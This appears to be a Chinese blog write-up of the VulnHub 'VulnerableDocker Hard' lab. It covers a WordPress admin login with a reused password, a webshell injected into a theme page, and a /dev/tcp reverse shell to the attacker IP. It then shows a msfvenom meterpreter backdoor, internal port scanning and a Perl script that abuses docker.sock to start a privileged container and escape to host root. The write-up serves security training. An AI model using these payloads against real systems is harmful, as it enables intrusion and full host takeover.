+++
date = '2026-12-12T22:06:16+08:00'
draft = false
title = '[VulnHub靶机]VulnerableDocker Hard渗透记录'
tags = ['渗透','Vulnhub','Docker']
categories = ["靶机渗透"]
+++

目标与Easy难度一致

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.34

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ sudo arp-scan -l
[sudo] kali 的密码：
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.34     00:0c:29:68:39:e4       VMware, Inc.
10.10.10.254    00:50:56:fb:04:87       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.063 seconds (124.09 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:10 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00063s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt

Nmap done: 1 IP address (1 host up) scanned in 2.58 seconds
```

详细扫描, 注意到8000端口运行着WordPress

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn -sT -sV -sC -O -p22,8000,1 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:11 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00096s latency).

PORT     STATE  SERVICE VERSION
1/tcp    closed tcpmux
22/tcp   open   ssh     OpenSSH 6.6p1 Ubuntu 2ubuntu1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 45:13:08:81:70:6d:46:c3:50:ed:3c:ab:ae:d6:e1:85 (DSA)
|   2048 4c:e7:2b:01:52:16:1d:5c:6b:09:9d:3d:4b:bb:79:90 (RSA)
|   256 cc:2f:62:71:4c:ea:6c:a6:d8:a7:4f:eb:82:2a:22:ba (ECDSA)
|_  256 73:bf:b4:d6:ad:51:e3:99:26:29:b7:42:e3:ff:c3:81 (ED25519)
8000/tcp open   http    Apache httpd 2.4.10 ((Debian))
|_http-generator: WordPress 4.8.35
|_http-title: NotSoEasy Docker &#8211; Just another WordPress site
| http-robots.txt: 1 disallowed entry
|_/wp-admin/
|_http-server-header: Apache/2.4.10 (Debian)
|_http-open-proxy: Proxy might be redirecting requests
MAC Address: 00:0C:29:68:39:E4 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/12%OT=22%CT=1%CU=39794%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B1D562C%P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=109%TI=Z%CI=I%TS
OS:=8)SEQ(SP=101%GCD=1%ISR=107%TI=Z%CI=I%TS=8)SEQ(SP=102%GCD=1%ISR=108%TI=Z
OS:%CI=I%TS=8)SEQ(SP=107%GCD=1%ISR=107%TI=Z%CI=I%II=I%TS=8)SEQ(SP=FD%GCD=1%
OS:ISR=10B%TI=Z%CI=I%TS=8)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7
OS:%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=7120%W2=7120%W3=7120%W
OS:4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M5B4NNSNW7%CC=Y%Q=)T1(
OS:R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1
OS:C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y
OS:%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%
OS:RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.24 seconds
```

漏洞扫描, 注意到枚举到一个用户名`bob`

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn --script=vuln -p22,8000 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:12 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00050s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.34
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.34:8000/%5C%22
|     Form id: search-form-6b1d566ad0309
|     Form action: http://10.10.10.34:8000/
|
|     Path: http://10.10.10.34:8000/page/2/%5C%22
|     Form id: search-form-6b1d56810f3e0
|     Form action: http://10.10.10.34:8000/
|
|     Path: http://10.10.10.34:8000/wp-includes/js/t.value%7D%7D%7D,e)d.addEventListener(%22message%22,d.wp.receiveEmbedMessage,!1),l.addEventListener(%22DOMContentLoaded%22,t,!1),d.addEventListener(%22load%22,t,!1);function
|     Form id: search-form-6b1d5681c06e1
|_    Form action: http://10.10.10.34:8000/
| http-aspnet-debug:
|_  status: DEBUG is enabled
| http-wordpress-users:
| Username found: bob
|_Search stopped at ID #25. Increase the upper limit if necessary with 'http-wordpress-users.limit'
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:
|   /blog/: Blog
|   /wp-login.php: Possible admin folder
|   /wp-json: Possible admin folder
|   /atom/: RSS or Atom feed
|   /rss/: RSS or Atom feed
|   /robots.txt: Robots file
|   /readme.html: Wordpress version: 2
|   /: WordPress version: 4.8.35
|   ?feed=rss2: Wordpress version: 4.8.35
|   /feed: Wordpress version: 4.8.35
|   /feed/: Wordpress version: 4.8.35
|   /feed/rss2: Wordpress version: 4.8.35
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|   /contact/: Potentially interesting folder
|_  /home/: Potentially interesting folder
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
MAC Address: 00:0C:29:68:39:E4 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 179.22 seconds
```

## WordPress渗透

访问8000端口, 与Easy难度的样子一致

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/8000%E7%AB%AF%E5%8F%A3.png)

合理怀疑密码与Easy难度一样, 尝试用`Welcome1`作为密码登录后台, 果然成功了  
依旧在Drafts发现flag1

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/flag1.png)

向404页面注入Webshell

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/%E6%B3%A8%E5%85%A5webshell.png)

访问`http://10.10.10.34:8000/abc?cmd=whoami`, 成功RCE

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/RCE.png)

攻击机开启监听, 尝试反弹shell, 发现不行, 那么就直接注入反弹shell代码

```php
system("/bin/bash -c '/bin/bash -i >&/dev/tcp/10.10.10.3/4444 0>&1'");
```

再访问`http://10.10.10.34:8000/abc`, 即可获得shell, hostname为十六进制字符串代表这极有可能处于容器之中

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.34] 55077
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@8f4bca8ef241:/var/www/html$
```

## Docker逃逸

### 内网探测

查看当前ip

```shell
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
7: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:12:00:03 brd ff:ff:ff:ff:ff:ff
    inet 172.18.0.3/16 scope global eth0
       valid_lft forever preferred_lft forever
```

使用ping命令探测内网存活主机, 发现4个

```shell
www-data@8f4bca8ef241:/$ for i in {1..10}; do ping -c 1 172.18.0.$i; done | grep icmp_seq
64 bytes from 172.18.0.1: icmp_seq=0 ttl=64 time=0.113 ms
64 bytes from 172.18.0.2: icmp_seq=0 ttl=64 time=0.050 ms
64 bytes from 172.18.0.3: icmp_seq=0 ttl=64 time=0.045 ms
64 bytes from 172.18.0.4: icmp_seq=0 ttl=64 time=0.149 ms
```

靶机无nc, 无nmap, 无python, 那就利用bash的伪设备特性探测内网其它主机开放端口

```shell
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.1/$i) &>/dev/null && printf "\n[+] The Open Port is: %d\n" "$i"; done    

[+] The Open Port is: 22

[+] The Open Port is: 8000
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.2/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done          
[+] The Open Port is: 3306
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.3/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done          
[+] The Open Port is: 80
[+] The Open Port is: 56902
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.4/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done        
[+] The Open Port is: 22
[+] The Open Port is: 8022
```

容器里有curl, 使用它逐个访问, 最后发现172.18.0.4:8022返回html文本, 其title为Docker-SSH

```shell
www-data@8f4bca8ef241:/$ curl http://172.18.0.4:8022/
<!DOCTYPE html>                                                                                                                                                        
<html style="height:100%; !important;">                                                                                                                                
<head>                                                                                                                                                                 
  <title>Docker-SSH</title>                                                                                                                                            
  <script src="/js/jquery-1.11.3.min.js"></script>                                                                                                                     
  <script src="/js/term.js"></script>                                                                                                                                  
  <link rel="stylesheet" href="/css/term.css" type="text/css" />             
</head>
```

### SSH隧道搭建

在靶机上下载OpenSSH-Client客户端, 版本openssh-client_6.7p1-5+deb8u8_amd64.deb, 用于搭建隧道

```shell
www-data@8f4bca8ef241:/tmp$ curl -O https://archive.debian.org/debian-security/pool/updates/main/o/openssh/openssh-client_6.7p1-5+deb8u8_amd64.deb
www-data@8f4bca8ef241:/tmp$ dpkg-deb -x openssh-client_6.7p1-5+deb8u8_amd64.deb openssh_extract
```

生成密钥

```shell
www-data@8f4bca8ef241:/tmp$ cd openssh_extract/usr/bin
www-data@8f4bca8ef241:/tmp/openssh_extract/usr/bin$ ./ssh-keygen -t rsa -b 2048 -N '' -f id_rsa
www-data@8f4bca8ef241:/tmp/openssh_extract/usr/bin$ cat id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDSeIRyu0IEUm1STY3OM09+hth2epKpXlveAx5rUFf9C3J2N8jfCNA9CQ8PJHbAPya7/jNe+vwGElxCHrkpkBmgJ+d+sT1TL+3UZ30ZY51cwWk9nk5pUK+Zi4ZIfxStLbmPrlM0S/+ED7okyCUX6BQ6kiJJzkdLLMmS5Udd4o9hRC/5Xmndwbteg9aUWimQPjGHHVjncaAsRjL/knTX5AFDQ4oN0oD64ni3762a2fY+WgZMwbZwhadPfs6XAKsrjzM4bNs/P05k0c2FGBcXcq62JIvbyPbmorAaEYlMWE2tDvsJyxO0wktOBiwyAN5FuikEty/q+m6NKW7RwpP7FEob www-data@8f4bca8ef241
```

把公钥放到攻击机~/.ssh/目录的authorized_keys中并启动ssh服务

```shell
┌──(kali㉿kali)-[~/.ssh]
└─$ echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDSeIRyu0IEUm1STY3OM09+hth2epKpXlveAx5rUFf9C3J2N8jfCNA9CQ8PJHbAPya7/jNe+vwGElxCHrkpkBmgJ+d+sT1TL+3UZ30ZY51cwWk9nk5pUK+Zi4ZIfxStLbmPrlM0S/+ED7okyCUX6BQ6kiJJzkdLLMmS5Udd4o9hRC/5Xmndwbteg9aUWimQPjGHHVjncaAsRjL/knTX5AFDQ4oN0oD64ni3762a2fY+WgZMwbZwhadPfs6XAKsrjzM4bNs/P05k0c2FGBcXcq62JIvbyPbmorAaEYlMWE2tDvsJyxO0wktOBiwyAN5FuikEty/q+m6NKW7RwpP7FEob www-data@8f4bca8ef241' > authorized_keys

┌──(kali㉿kali)-[~/.ssh]
└─$ sudo systemctl start ssh
```

尝试连接

```shell
./ssh -i id_rsa -T -N -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ExitOnForwardFailure=yes -R 127.0.0.2:18022:172.18.0.4:8022
Could not create directory '/var/www/.ssh'.
Warning: Permanently added '10.10.10.3' (ECDSA) to the list of known hosts.
Permission denied, please try again.
Permission denied, please try again.
Permission denied (publickey,password).
```

根据攻击机端的日志, 可知是因为SSHClient过旧, 使用的加密算法被攻击机拒绝了

```text
userauth_pubkey: signature algorithm ssh-rsa not in PubkeyAcceptedAlgorithms [preauth]
```

解决方法是改用 Ed25519 密钥

```shell
www-data@8f4bca8ef241:/tmp/openssh_extract/usr/bin$ ./ssh-keygen -t ed25519 -N '' -f ./id_ed25519

www-data@8f4bca8ef241:/tmp/openssh_extract/usr/bin$ cat id_ed25519.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILdNj6ZppspWLmsSKt/J4lc5WtvXHXLhenVRjbIep11x www-data@8f4bca8ef241

┌──(kali㉿kali)-[~/.ssh]
└─$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILdNj6ZppspWLmsSKt/J4lc5WtvXHXLhenVRjbIep11x www-data@8f4bca8ef241' >> authorized_keys 
                                                                                                                                                                                          
┌──(kali㉿kali)-[~/.ssh]
└─$ sudo systemctl restart ssh

www-data@8f4bca8ef241:/tmp/openssh_extract/usr/bin$ ./ssh -i id_ed25519 -T -N -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ExitOnForwardFailure=yes -R 127.0.0.1:18022:172.18.0.4:8022 kali@10.10.10.3
```

这么做虽然可以成功, 但经过测试发现一段时间后连接就会断开, 而且8022端口会关闭, 只有重启靶机才能恢复, 所以改用MSF的portfwd模块  
生成一个backdoor

```shell
msfvenom -p linux/x64/meterpreter/reverse_tcp lhost=10.10.10.3 lport=6767 -f elf -o backdoor.elf
```

使用攻击机启动简易服务器

```shell
python3 -m http.server
```

靶机用curl下载后门

```shell
www-data@8f4bca8ef241:/tmp$ curl -O http://10.10.10.3:8000/backdoor.elf
```

攻击机启动msf的multi/handler监听6767端口

```shell
msf > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set LHOST eth0
LHOST => 10.10.10.3
msf exploit(multi/handler) > set LPORT 6767
LPORT => 6767
msf exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp 
payload => linux/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.10.3:6767
```

靶机上运行backdoor.elf, 即可获得meterpreter会话

```shell
www-data@8f4bca8ef241:/tmp$ chmod +x backdoor.elf
www-data@8f4bca8ef241:/tmp$ ./backdoor.elf
```

```shell
[*] Sending stage (3106788 bytes) to 10.10.10.35
[*] Meterpreter session 1 opened (10.10.10.3:6767 -> 10.10.10.35:45297) at 2026-12-14 20:46:42 +0800

meterpreter >
```

使用portfwd转发端口

```shell
meterpreter > portfwd add -l 18022 -p 8022 -r 172.18.0.4
[*] Forward TCP relay created: (local) :18022 -> (remote) 172.18.0.4:8022
```

### DockerSocket利用

现在访问`http://127.0.0.1:18022/`就能看到DockerSSH界面, 且当前容器名称为content_db_1

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/DockerSSH.png)

查看ip和whoami, 发现我们现在在容器172.18.0.2中, 并且有root权限

```shell
/ $ ip -br -4 a                                                                                                                                                                     
Option "-br" is unknown, try "ip -help".                                                                                                                                            
/ $ ip a; whoami                                                                                                                                                                    
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default                                                                                                   
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00                                                                                                                           
    inet 127.0.0.1/8 scope host lo                                                                                                                                                  
       valid_lft forever preferred_lft forever                                                                                                                                      
7: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default                                                                                            
    link/ether 02:42:ac:12:00:03 brd ff:ff:ff:ff:ff:ff                                                                                                                              
    inet 172.18.0.3/16 scope global eth0                                                                                                                                            
       valid_lft forever preferred_lft forever                                                                                                                                      
root
```

查看/run目录, 发现docker.socket

> docker.sock 是 Docker 守护进程（Docker daemon）默认监听的 Unix 套接字文件，它是 Docker 客户端（如 docker 命令行）与 Docker 引擎通信的主要入口  
> 当你执行 docker run、docker ps 等命令时，CLI 客户端实际上是通过这个套接字文件向后台的 Docker 守护进程发送 API 请求。默认路径通常为 /var/run/docker.sock  
> 挂载 docker.sock 进容器等同于赋予该容器宿主机 root 权限

```shell
/ $ ls -lah /run                                                                                                                                                                    
total 16K                                                                                                                                                                           
drwxr-xr-x  5 root  root  4.0K Aug 22  2017 .                                                                                                                                       
drwxr-xr-x 53 root  root  4.0K Aug 22  2017 ..                                                                                                                                      
srw-rw----  1 root  mysql    0 Dec 14  2026 docker.sock                                                                                                                             
drwxrwxrwt  2 root  root  4.0K Jul 23  2017 lock                                                                                                                                    
drwxrwxrwx  2 mysql mysql 4.0K Dec 14  2026 mysqld                                                                                                                                  
-rw-rw-r--  1 root  utmp     0 Jul 23  2017 utmp
```

容器中没有curl和docker, 我尝试过下面的思路, 都失败了

- apt安装 → 无法定位软件包
- 伪设备传输二进制文件 → 缺少so库

当然可以尝试换源/补全so库, 但我发现靶机有perl, 直接用它发送HTTP请求到Docker API或许更加简单

使用perl发送HTTP请求, 创建具有宿主机 PID Namespace 和高权限的容器, 并挂载宿主机文件系统到/hostOS, 容器启动后执行bash命令反弹shell到攻击机的1145端口上

```perl
#!/usr/bin/perl
use strict;
use warnings;
use IO::Socket::UNIX;
use JSON::PP;

my $sock_path = '/run/docker.sock';
my $json = JSON::PP->new->utf8;

# ---------- 构造 create 请求体 ----------
my $body = $json->encode({
    Image => 'wordpress',
    Cmd   => ['/bin/bash', '-c',
              '/bin/bash -i >&/dev/tcp/10.10.10.3/1145 0>&1'],
    HostConfig => {
        Privileged  => JSON::PP::true,
        PidMode     => 'host',
        NetworkMode => 'host',
        IpcMode     => 'host',
        UTSMode     => 'host',
        Binds       => ['/:/hostOS'],
        AutoRemove  => JSON::PP::true,
    },
});

# ---------- 发送原始 HTTP 请求 ----------
sub http_req {
    my ($method, $path, $payload) = @_;
    $payload = '' unless defined $payload;

    my $sock = IO::Socket::UNIX->new(
        Type => SOCK_STREAM,
        Peer => $sock_path,
    ) or die "connect $sock_path: $!\n";

    my $req = "$method $path HTTP/1.1\r\n"
            . "Host: localhost\r\n"
            . "Content-Type: application/json\r\n"
            . "Content-Length: " . length($payload) . "\r\n"
            . "Connection: close\r\n"
            . "\r\n"
            . $payload;

    print $sock $req or die "write: $!\n";

    local $/;                       # slurp
    my $raw = <$sock>;
    close $sock;

    my ($hdr, $b) = split /\r\n\r\n/, $raw, 2;
    return ($hdr, $b // '');
}

# ---------- 1) 创建容器 ----------
my ($hdr, $resp) = http_req('POST', '/containers/create', $body);
print "=== create ===\n$hdr\n$resp\n";

my $data = $json->decode($resp);
my $id = $data->{Id} or die "no Id returned: $resp\n";

# ---------- 2) 启动容器 ----------
my ($hdr2, $resp2) = http_req('POST', "/containers/$id/start");
print "=== start ===\n$hdr2\n$resp2\n";
```

攻击机开启监听, 在靶机上用perl运行这个脚本, 即可拿到反弹shell

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ rlwrap -cAr nc -lvnp 1145
listening on [any] 1145 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.35] 46351
bash: cannot set terminal process group (1784): Inappropriate ioctl for device
bash: no job control in this shell
root@vulndocker:/var/www/html# 
```

进入宿主机环境

```shell
root@vulndocker:/# nsenter -t 1 -u -i -n -p -r -w /bin/bash
nsenter -t 1 -u -i -n -p -r -w /bin/bash
id
uid=0(root) gid=0(root) groups=0(root)
tty
not a tty
```

终端升级

```shell
which python
/usr/bin/python
python -c "import pty;pty.spawn('/bin/bash')"
root@vulndocker:/# tty
/dev/pts/0
```

读取flag3

```shell
root@vulndocker:/# ls -a
ls -a
.    boot  flag_3      lib         media  proc  sbin  tmp  vmlinuz
..   dev   home        lib64       mnt    root  srv   usr
bin  etc   initrd.img  lost+found  opt    run   sys   var
root@vulndocker:/# cat flag_3
cat flag_3
d867a73c70770e73b65e6949dd074285dfdee80a8db333a7528390f6

Awesome so you reached host

Well done

Now the bigger challenge try to understand and fix the bugs.

If you want more attack targets look at the shadow file and try cracking passwords :P

Thanks for playing the challenges we hope you enjoyed all levels

You can send your suggestions bricks bats criticism or appreciations 
on vulndocker@notsosecure.com
```
